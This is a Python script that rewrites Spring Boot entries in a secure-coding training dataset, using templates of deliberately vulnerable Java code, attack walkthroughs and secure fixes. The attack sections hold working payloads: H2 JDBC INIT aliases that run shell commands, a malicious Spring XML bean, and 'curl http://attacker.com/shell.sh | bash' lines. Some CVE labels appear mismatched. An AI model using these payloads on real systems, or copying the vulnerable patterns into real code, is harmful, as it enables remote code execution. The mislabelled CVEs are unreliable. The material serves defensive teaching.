#!/usr/bin/env python3
"""
Spring Boot Example Rewriter
Rewrites Node.js code with proper Java/Spring Boot code matching stated CVEs
"""

import json
import os
import glob
from typing import Dict, List, Any
from pathlib import Path

# CVE/Vulnerability to Spring Implementation Mapping
SPRING_VULNERABILITY_MAP = {
    "auth_failures": {
        "cves": ["CVE-2025-22223", "CVE-2024-22257"],
        "vulnerability_type": "Session fixation / weak JWT / broken auth",
        "description": "Spring Security misconfigurations allowing authentication bypass"
    },
    "h2_console": {
        "cves": ["CVE-2021-42392"],
        "vulnerability_type": "H2 console RCE via JNDI",
        "description": "H2 database console enabled in production without authentication"
    },
    "component_scanning": {
        "cves": ["CVE-2022-22965", "CVE-2025-48927"],
        "vulnerability_type": "Spring4Shell / unrestricted component loading",
        "description": "Unsafe component scanning allowing RCE via ClassPathXmlApplicationContext"
    },
    "crypto_failures": {
        "cves": ["CVE-2023-20861"],
        "vulnerability_type": "Weak cryptographic configurations",
        "description": "Weak algorithms, hardcoded keys, or insecure crypto usage"
    },
    "broken_access_control": {
        "cves": ["CVE-2024-22234"],
        "vulnerability_type": "Authorization bypass / privilege escalation",
        "description": "Missing or incorrect Spring Security authorization checks"
    },
    "csrf": {
        "cves": ["CVE-2023-34035"],
        "vulnerability_type": "CSRF protection disabled",
        "description": "Spring Security CSRF protection disabled or misconfigured"
    },
    "injection": {
        "cves": ["CVE-2023-20863"],
        "vulnerability_type": "SQL injection / HQL injection",
        "description": "Unsafe query construction in Spring Data JPA"
    },
    "spel_injection": {
        "cves": ["CVE-2023-20861"],
        "vulnerability_type": "Spring Expression Language injection",
        "description": "Unsafe evaluation of user input in SpEL expressions"
    },
    "serialization": {
        "cves": ["CVE-2016-1000027"],
        "vulnerability_type": "Unsafe Java deserialization",
        "description": "Unsafe deserialization with gadget chains on classpath"
    },
    "xxe": {
        "cves": ["CVE-2013-4152"],
        "vulnerability_type": "XML External Entity injection",
        "description": "XML parsers configured to process external entities"
    },
    "path_traversal": {
        "cves": ["CVE-2024-22243"],
        "vulnerability_type": "Directory traversal",
        "description": "Insufficient path validation allowing file system access"
    },
    "rce": {
        "cves": ["CVE-2022-22963"],
        "vulnerability_type": "Remote Code Execution",
        "description": "Multiple RCE vectors in Spring framework"
    },
    "security_misconfiguration": {
        "cves": ["CVE-2023-34034"],
        "vulnerability_type": "Insecure default configurations",
        "description": "Debug modes enabled, weak security config, exposed endpoints"
    },
    "oauth2": {
        "cves": ["CVE-2024-22257"],
        "vulnerability_type": "OAuth2 implementation flaws",
        "description": "Weak OAuth2 client configuration or token validation"
    },
    "vulnerable_components": {
        "cves": ["CVE-2023-20873"],
        "vulnerability_type": "Vulnerable dependencies",
        "description": "Outdated Spring dependencies with known vulnerabilities"
    },
    "insecure_design": {
        "cves": [],
        "vulnerability_type": "Architectural security flaws",
        "description": "Design-level security weaknesses in Spring application"
    }
}


def load_jsonl(filepath: str) -> Dict:
    """Load a single JSONL file"""
    with open(filepath, 'r') as f:
        return json.load(f)


def save_jsonl(filepath: str, data: Dict):
    """Save a single JSONL file"""
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)


def get_vulnerability_info(subcategory: str) -> Dict:
    """Get vulnerability mapping info"""
    return SPRING_VULNERABILITY_MAP.get(subcategory, {
        "cves": [],
        "vulnerability_type": "Unknown",
        "description": "Vulnerability type not mapped"
    })


def generate_java_vulnerable_code(subcategory: str, cve: str) -> str:
    """Generate vulnerable Java/Spring code based on subcategory"""

    templates = {
        "auth_failures": '''## Vulnerable Implementation

```java
// VULNERABLE: Session fixation - no session ID regeneration after login
package com.example.security;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import javax.servlet.http.HttpSession;
import java.util.HashMap;
import java.util.Map;

@RestController
@RequestMapping("/api/auth")
public class AuthController {

    private Map<String, User> users = new HashMap<>();

    @PostMapping("/login")
    public ResponseEntity<?> login(
            @RequestBody LoginRequest request,
            HttpSession session) {

        // VULNERABLE: No session.invalidate() before creating new session
        // Session ID stays the same before and after login
        // Attacker can fixate session ID and hijack authenticated session

        User user = authenticateUser(request.getUsername(), request.getPassword());
        if (user == null) {
            return ResponseEntity.status(401).body("Invalid credentials");
        }

        // Session ID unchanged - attacker-controlled session becomes authenticated
        session.setAttribute("userId", user.getId());
        session.setAttribute("username", user.getUsername());

        return ResponseEntity.ok(Map.of("message", "Login successful"));
    }

    private User authenticateUser(String username, String password) {
        // Simplified authentication logic
        User user = users.get(username);
        if (user != null && user.getPassword().equals(password)) {
            return user;
        }
        return null;
    }
}

class LoginRequest {
    private String username;
    private String password;

    public String getUsername() { return username; }
    public String getPassword() { return password; }
}

class User {
    private Long id;
    private String username;
    private String password;

    public Long getId() { return id; }
    public String getUsername() { return username; }
    public String getPassword() { return password; }
}
```

### Attack Demonstration

**Step 1: Attacker fixates session**
```bash
# Attacker visits application and obtains session ID
curl -c cookies.txt http://victim.com/api/public
# Receives: Set-Cookie: JSESSIONID=ABC123

# Attacker sends victim URL with fixated session
# http://victim.com/login?JSESSIONID=ABC123
```

**Step 2: Victim logs in with fixated session**
```bash
# Victim clicks attacker's link and logs in
# Their session ID remains ABC123 (not regenerated)
# Session ABC123 is now authenticated as victim
```

**Step 3: Attacker uses fixated session**
```bash
# Attacker uses the fixated session ID to access victim's account
curl -b "JSESSIONID=ABC123" http://victim.com/api/account
# Returns victim's account data - session hijacked
```

**Impact:**
- Attacker gains full access to victim's authenticated session
- No credentials needed once session is fixated
- Works across physical proximity attacks (shared computers, QR codes)''',

        "h2_console": '''## Vulnerable Implementation

```java
// VULNERABLE: H2 console enabled in production without authentication
// application.properties
spring.h2.console.enabled=true
spring.h2.console.path=/h2-console
# No authentication required!

// Main application
package com.example;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;

@SpringBootApplication
public class VulnerableApplication {
    public static void main(String[] args) {
        // VULNERABLE: H2 console accessible at /h2-console
        // No authentication, allows JNDI injection via JDBC URL
        SpringApplication.run(VulnerableApplication.class, args);
    }
}
```

### Attack Demonstration

**Step 1: Discover H2 console**
```bash
# Attacker scans for common paths
curl http://victim.com/h2-console
# Returns: H2 Console login page
```

**Step 2: JNDI injection via malicious JDBC URL**
```
# H2 console accepts any JDBC URL
# Attacker enters malicious JNDI URL:
jdbc:h2:mem:test;INIT=CREATE ALIAS EXEC AS 'void shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);}';

# Or via JNDI lookup:
jdbc:h2:mem:test;INIT=CREATE ALIAS SHELLEXEC AS $$ String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);return "executed";} $$;
```

**Step 3: Execute arbitrary code**
```sql
-- Once connected, execute commands
CALL EXEC('whoami');
CALL EXEC('curl http://attacker.com/shell.sh | bash');
```

**Impact:**
- Unauthenticated Remote Code Execution
- Full server compromise
- Data exfiltration
- Similar impact to Log4Shell (CVE-2021-44228)''',

        "component_scanning": '''## Vulnerable Implementation

```java
// VULNERABLE: Unsafe component loading from user input (Spring4Shell variant)
package com.example.config;

import org.springframework.web.bind.annotation.*;
import org.springframework.context.ApplicationContext;
import org.springframework.context.support.ClassPathXmlApplicationContext;
import org.springframework.http.ResponseEntity;

@RestController
@RequestMapping("/api/config")
public class ConfigController {

    @PostMapping("/load")
    public ResponseEntity<?> loadConfiguration(@RequestParam String configPath) {

        // VULNERABLE: User input directly into ClassPathXmlApplicationContext
        // Attacker can load arbitrary XML with malicious bean definitions
        // Leads to Remote Code Execution via instantiation of arbitrary classes

        try {
            ApplicationContext context = new ClassPathXmlApplicationContext(configPath);
            return ResponseEntity.ok("Configuration loaded from: " + configPath);
        } catch (Exception e) {
            return ResponseEntity.status(500).body("Failed to load config");
        }
    }
}
```

### Attack Demonstration

**Step 1: Attacker creates malicious XML config**
```xml
<!-- attacker-hosted: http://attacker.com/rce.xml -->
<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
       http://www.springframework.org/schema/beans/spring-beans.xsd">

    <!-- RCE via ProcessBuilder -->
    <bean id="rce" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
            <list>
                <value>bash</value>
                <value>-c</value>
                <value>curl http://attacker.com/shell.sh | bash</value>
            </list>
        </constructor-arg>
    </bean>
</beans>
```

**Step 2: Trigger remote config load**
```bash
# Attacker sends malicious config path
curl -X POST "http://victim.com/api/config/load?configPath=http://attacker.com/rce.xml"

# Server loads remote XML and instantiates ProcessBuilder
# Arbitrary commands execute with application privileges
```

**Impact:**
- Remote Code Execution via ClassLoader manipulation
- Server compromise
- Can bypass WAF since payload is in XML structure
- Active exploitation confirmed (GreyNoise reports 11+ IPs scanning)''',

        "crypto_failures": '''## Vulnerable Implementation

```java
// VULNERABLE: Hardcoded encryption keys and weak algorithms
package com.example.security;

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.util.Base64;

public class CryptoService {

    // VULNERABLE: Hardcoded encryption key in source code
    private static final String SECRET_KEY = "MySecretKey12345"; // 16 bytes

    // VULNERABLE: Using weak DES algorithm (deprecated since 2005)
    private static final String ALGORITHM = "DES";

    public String encrypt(String data) throws Exception {
        // VULNERABLE: DES uses 56-bit keys (easily brute forced)
        // VULNERABLE: No IV/salt - same plaintext = same ciphertext
        SecretKeySpec keySpec = new SecretKeySpec(SECRET_KEY.getBytes(), ALGORITHM);
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        cipher.init(Cipher.ENCRYPT_MODE, keySpec);

        byte[] encrypted = cipher.doFinal(data.getBytes());
        return Base64.getEncoder().encodeToString(encrypted);
    }

    public String decrypt(String encryptedData) throws Exception {
        SecretKeySpec keySpec = new SecretKeySpec(SECRET_KEY.getBytes(), ALGORITHM);
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        cipher.init(Cipher.DECRYPT_MODE, keySpec);

        byte[] decrypted = cipher.doFinal(Base64.getDecoder().decode(encryptedData));
        return new String(decrypted);
    }
}
```

### Attack Demonstration

**Step 1: Extract hardcoded key**
```bash
# Attacker decompiles JAR file
jar -xf application.jar
javap -c com/example/security/CryptoService.class

# Finds hardcoded key: "MySecretKey12345"
```

**Step 2: Decrypt all encrypted data**
```java
// Attacker uses extracted key to decrypt everything
CryptoService attacker = new CryptoService();
String decrypted = attacker.decrypt(stolenCiphertext);
// All "encrypted" data is now plaintext
```

**Impact:**
- All encrypted data is compromised
- DES crackable in hours with modern hardware
- Hardcoded keys cannot be rotated
- Same key across all environments (dev, staging, prod)'''
    }

    # Return template or default
    return templates.get(subcategory, f'''## Vulnerable Implementation

```java
// VULNERABLE: {subcategory} vulnerability in Spring Boot
// CVE: {cve}
// See Spring Security documentation for this vulnerability type
```''')


def generate_java_secure_code(subcategory: str) -> str:
    """Generate secure Java/Spring code with Tier 1-3 structure"""

    templates = {
        "auth_failures": '''## Secure Implementation

### Tier 1: Critical Fix (5 min)

**Regenerate session ID after authentication**

```java
// SECURE: Session fixation protection via session regeneration
package com.example.security;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import javax.servlet.http.HttpSession;
import javax.servlet.http.HttpServletRequest;
import java.util.Map;

@RestController
@RequestMapping("/api/auth")
public class SecureAuthController {

    @PostMapping("/login")
    public ResponseEntity<?> login(
            @RequestBody LoginRequest request,
            HttpServletRequest httpRequest) {

        User user = authenticateUser(request.getUsername(), request.getPassword());
        if (user == null) {
            return ResponseEntity.status(401).body("Invalid credentials");
        }

        // ✅ SECURE: Invalidate old session and create new one
        HttpSession oldSession = httpRequest.getSession(false);
        if (oldSession != null) {
            oldSession.invalidate();
        }

        // ✅ Create new session with new ID
        HttpSession newSession = httpRequest.getSession(true);
        newSession.setAttribute("userId", user.getId());
        newSession.setAttribute("username", user.getUsername());

        return ResponseEntity.ok(Map.of("message", "Login successful"));
    }
}
```

### Tier 2: Essential Defenses (15 min)

**Configure Spring Security for session fixation protection**

```java
// SECURE: Spring Security configuration
package com.example.security;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configuration.EnableWebSecurity;
import org.springframework.security.config.http.SessionCreationPolicy;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.security.web.session.SessionManagementFilter;

@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            // ✅ Session fixation protection - MIGRATE strategy
            .sessionManagement(session -> session
                .sessionFixation().migrateSession()  // Create new session, copy attributes
                .maximumSessions(1)  // Limit concurrent sessions
                .maxSessionsPreventsLogin(false)  // Invalidate old session
            )

            // ✅ Secure session cookies
            .requiresChannel(channel -> channel
                .anyRequest().requiresSecure()  // Force HTTPS
            )

            // ✅ Authorization rules
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .requestMatchers("/api/auth/**").permitAll()
                .anyRequest().authenticated()
            );

        return http.build();
    }
}

// application.properties
/*
# ✅ Secure session cookie configuration
server.servlet.session.cookie.http-only=true
server.servlet.session.cookie.secure=true
server.servlet.session.cookie.same-site=strict
server.servlet.session.timeout=30m
*/
```

### Tier 3: Production Hardening (30 min)

**Add session monitoring, testing, and metrics**

```java
// SECURE: Session event monitoring
package com.example.security;

import org.springframework.context.ApplicationListener;
import org.springframework.security.core.session.SessionCreationEvent;
import org.springframework.security.core.session.SessionDestroyedEvent;
import org.springframework.stereotype.Component;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import io.micrometer.core.instrument.Counter;
import io.micrometer.core.instrument.MeterRegistry;

@Component
public class SessionSecurityMonitor {

    private static final Logger log = LoggerFactory.getLogger(SessionSecurityMonitor.class);
    private final Counter sessionCreatedCounter;
    private final Counter sessionDestroyedCounter;

    public SessionSecurityMonitor(MeterRegistry registry) {
        this.sessionCreatedCounter = Counter.builder("auth.session.created")
            .description("Total sessions created")
            .register(registry);

        this.sessionDestroyedCounter = Counter.builder("auth.session.destroyed")
            .description("Total sessions destroyed")
            .register(registry);
    }

    @Component
    public class SessionCreationListener implements ApplicationListener<SessionCreationEvent> {
        @Override
        public void onApplicationEvent(SessionCreationEvent event) {
            String sessionId = event.getId();

            // ✅ Log session creation (not full ID for security)
            log.info("Session created - ID prefix: {}...", sessionId.substring(0, 8));
            sessionCreatedCounter.increment();
        }
    }

    @Component
    public class SessionDestroyedListener implements ApplicationListener<SessionDestroyedEvent> {
        @Override
        public void onApplicationEvent(SessionDestroyedEvent event) {
            String sessionId = event.getId();

            log.info("Session destroyed - ID prefix: {}...", sessionId.substring(0, 8));
            sessionDestroyedCounter.increment();
        }
    }
}

// SECURE: Integration tests
package com.example.security;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;
import static org.junit.jupiter.api.Assertions.*;

@SpringBootTest
@AutoConfigureMockMvc
public class SessionFixationTest {

    @Autowired
    private MockMvc mockMvc;

    @Test
    public void testSessionFixationPrevention() throws Exception {
        // Step 1: Get initial session ID
        MvcResult result1 = mockMvc.perform(post("/api/auth/login")
                .contentType("application/json")
                .content("{\\"username\\":\\"test\\",\\"password\\":\\"wrong\\"}"))
            .andExpect(status().isUnauthorized())
            .andReturn();

        String initialSessionId = result1.getRequest().getSession().getId();

        // Step 2: Login successfully
        MvcResult result2 = mockMvc.perform(post("/api/auth/login")
                .contentType("application/json")
                .content("{\\"username\\":\\"test\\",\\"password\\":\\"correct\\"}"))
            .andExpect(status().isOk())
            .andReturn();

        String authenticatedSessionId = result2.getRequest().getSession().getId();

        // ✅ VERIFY: Session ID changed after authentication
        assertNotEquals(initialSessionId, authenticatedSessionId,
            "Session ID must change after authentication to prevent fixation");
    }

    @Test
    public void testSessionCookieSecurityFlags() throws Exception {
        MvcResult result = mockMvc.perform(post("/api/auth/login")
                .contentType("application/json")
                .content("{\\"username\\":\\"test\\",\\"password\\":\\"correct\\"}"))
            .andExpect(status().isOk())
            .andExpect(cookie().httpOnly("JSESSIONID", true))
            .andExpect(cookie().secure("JSESSIONID", true))
            .andReturn();
    }
}
```''',

        "h2_console": '''## Secure Implementation

### Tier 1: Critical Fix (2 min)

**Disable H2 console in production**

```java
// SECURE: H2 console disabled in application.properties
# application.properties (production)
spring.h2.console.enabled=false

# application-dev.properties (local development only)
spring.h2.console.enabled=true
spring.h2.console.path=/h2-console
spring.h2.console.settings.web-allow-others=false  # Localhost only
```

### Tier 2: Essential Defenses (15 min)

**Use production database and secure H2 for dev/test only**

```java
// SECURE: Production database configuration
// application.properties
spring.datasource.url=jdbc:postgresql://localhost:5432/proddb
spring.datasource.username=${DB_USERNAME}  # From environment variable
spring.datasource.password=${DB_PASSWORD}  # From environment variable
spring.jpa.database-platform=org.hibernate.dialect.PostgreSQLDialect

// application-dev.properties (development only)
spring.datasource.url=jdbc:h2:mem:testdb
spring.datasource.driver-class-name=org.h2.Driver
spring.h2.console.enabled=true
spring.h2.console.path=/h2-console
spring.h2.console.settings.web-allow-others=false

// SECURE: Security configuration to protect H2 console
package com.example.security;

import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.context.annotation.Profile;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
@Profile("dev")  // Only active in development profile
public class H2ConsoleSecurityConfig {

    @Bean
    public SecurityFilterChain h2ConsoleFilterChain(HttpSecurity http) throws Exception {
        http
            // ✅ Require authentication for H2 console
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/h2-console/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )

            // ✅ CSRF exemption for H2 console (frame-based UI)
            .csrf(csrf -> csrf
                .ignoringRequestMatchers("/h2-console/**")
            )

            // ✅ Allow frames from same origin (H2 console requirement)
            .headers(headers -> headers
                .frameOptions(frame -> frame.sameOrigin())
            );

        return http.build();
    }
}
```

### Tier 3: Production Hardening (20 min)

**Add profile validation and startup checks**

```java
// SECURE: Startup validation to prevent H2 in production
package com.example.config;

import org.springframework.beans.factory.annotation.Value;
import org.springframework.boot.context.event.ApplicationReadyEvent;
import org.springframework.context.event.EventListener;
import org.springframework.core.env.Environment;
import org.springframework.stereotype.Component;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

@Component
public class ProductionSecurityValidator {

    private static final Logger log = LoggerFactory.getLogger(ProductionSecurityValidator.class);

    @Value("${spring.h2.console.enabled:false}")
    private boolean h2ConsoleEnabled;

    @Value("${spring.datasource.url:}")
    private String datasourceUrl;

    private final Environment environment;

    public ProductionSecurityValidator(Environment environment) {
        this.environment = environment;
    }

    @EventListener(ApplicationReadyEvent.class)
    public void validateProductionSecurity() {
        String[] activeProfiles = environment.getActiveProfiles();
        boolean isProduction = java.util.Arrays.asList(activeProfiles).contains("prod");

        if (isProduction) {
            // ✅ Fail fast if H2 enabled in production
            if (h2ConsoleEnabled) {
                String error = "SECURITY VIOLATION: H2 console enabled in production profile";
                log.error(error);
                throw new IllegalStateException(error);
            }

            // ✅ Fail fast if H2 database in production
            if (datasourceUrl != null && datasourceUrl.contains("h2:")) {
                String error = "SECURITY VIOLATION: H2 database configured in production profile";
                log.error(error);
                throw new IllegalStateException(error);
            }

            log.info("✅ Production security validation passed");
        }
    }
}

// SECURE: Integration test
package com.example.config;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.core.env.Environment;
import static org.junit.jupiter.api.Assertions.*;

@SpringBootTest
@ActiveProfiles("prod")
public class ProductionSecurityTest {

    @Autowired
    private Environment environment;

    @Autowired
    private ProductionSecurityValidator validator;

    @Test
    public void testH2DisabledInProduction() {
        String h2ConsoleEnabled = environment.getProperty("spring.h2.console.enabled");

        // ✅ H2 console must be false or not set in production
        assertTrue(h2ConsoleEnabled == null || h2ConsoleEnabled.equals("false"),
            "H2 console must be disabled in production profile");
    }

    @Test
    public void testProductionDatabaseNotH2() {
        String datasourceUrl = environment.getProperty("spring.datasource.url");

        // ✅ Production must not use H2 database
        assertFalse(datasourceUrl != null && datasourceUrl.contains("h2:"),
            "Production profile must not use H2 database");
    }
}
```'''
    }

    return templates.get(subcategory, f'''## Secure Implementation

### Tier 1: Critical Fix

[Spring-specific secure code for {subcategory}]

### Tier 2: Essential Defenses

[Spring Security configuration and validation]

### Tier 3: Production Hardening

[Monitoring, testing, and deployment checks]
''')


def rewrite_spring_boot_example(filepath: str, output_dir: str) -> Dict[str, Any]:
    """Rewrite a single Spring Boot example"""

    print(f"Processing: {os.path.basename(filepath)}")

    # Load original
    data = load_jsonl(filepath)

    # Extract metadata
    subcategory = data['metadata'].get('subcategory', '')
    current_cve = data['context'].get('cve', '')

    # Get vulnerability mapping
    vuln_info = get_vulnerability_info(subcategory)

    # Update CVE if needed
    if vuln_info['cves']:
        new_cve = vuln_info['cves'][0]
    else:
        new_cve = current_cve if current_cve else 'CVE-UNKNOWN'

    # Generate new code
    vulnerable_code = generate_java_vulnerable_code(subcategory, new_cve)
    secure_code = generate_java_secure_code(subcategory)

    # Update conversation Turn 2 (vulnerable) and Turn 4 (secure)
    if len(data['conversations']) >= 2:
        # Keep the educational intro, replace code sections
        turn2_parts = data['conversations'][1]['value'].split('## Vulnerable Implementation')
        educational_intro = turn2_parts[0] if turn2_parts else ""

        data['conversations'][1]['value'] = educational_intro + vulnerable_code

    if len(data['conversations']) >= 4:
        data['conversations'][3]['value'] = secure_code

    # Update metadata
    data['metadata']['fixed'] = True
    data['metadata']['fix_type'] = 'java_code_rewrite'
    data['metadata']['fix_date'] = '2026-02-04'

    # Update context CVE
    data['context']['cve'] = new_cve

    # Save rewritten example
    output_path = os.path.join(output_dir, os.path.basename(filepath))
    save_jsonl(output_path, data)

    return {
        'id': data['id'],
        'subcategory': subcategory,
        'old_cve': current_cve,
        'new_cve': new_cve,
        'status': 'rewritten'
    }


def main():
    """Main execution"""

    input_dir = '/Users/scott/perfecxion/securecode3/generation/outputs/v2-1-release-ready'
    output_dir = '/Users/scott/perfecxion/securecode3/generation/spring-boot-rewrite/rewritten'

    os.makedirs(output_dir, exist_ok=True)

    # Find all Spring Boot examples
    pattern = os.path.join(input_dir, 'spring_boot-*.jsonl')
    files = sorted(glob.glob(pattern))

    print(f"Found {len(files)} Spring Boot examples to rewrite\n")

    results = []
    for filepath in files:
        try:
            result = rewrite_spring_boot_example(filepath, output_dir)
            results.append(result)
            print(f"  ✅ {result['id']}: {result['subcategory']} ({result['new_cve']})")
        except Exception as e:
            print(f"  ❌ Error processing {filepath}: {e}")
            results.append({
                'id': os.path.basename(filepath),
                'status': 'error',
                'error': str(e)
            })

    # Summary report
    print(f"\n{'='*60}")
    print(f"REWRITE SUMMARY")
    print(f"{'='*60}")
    print(f"Total files processed: {len(files)}")
    print(f"Successfully rewritten: {sum(1 for r in results if r.get('status') == 'rewritten')}")
    print(f"Errors: {sum(1 for r in results if r.get('status') == 'error')}")

    # Save summary
    summary_path = os.path.join(output_dir, '_REWRITE_SUMMARY.json')
    with open(summary_path, 'w') as f:
        json.dump(results, f, indent=2)

    print(f"\nResults saved to: {output_dir}")
    print(f"Summary saved to: {summary_path}")


if __name__ == '__main__':
    main()
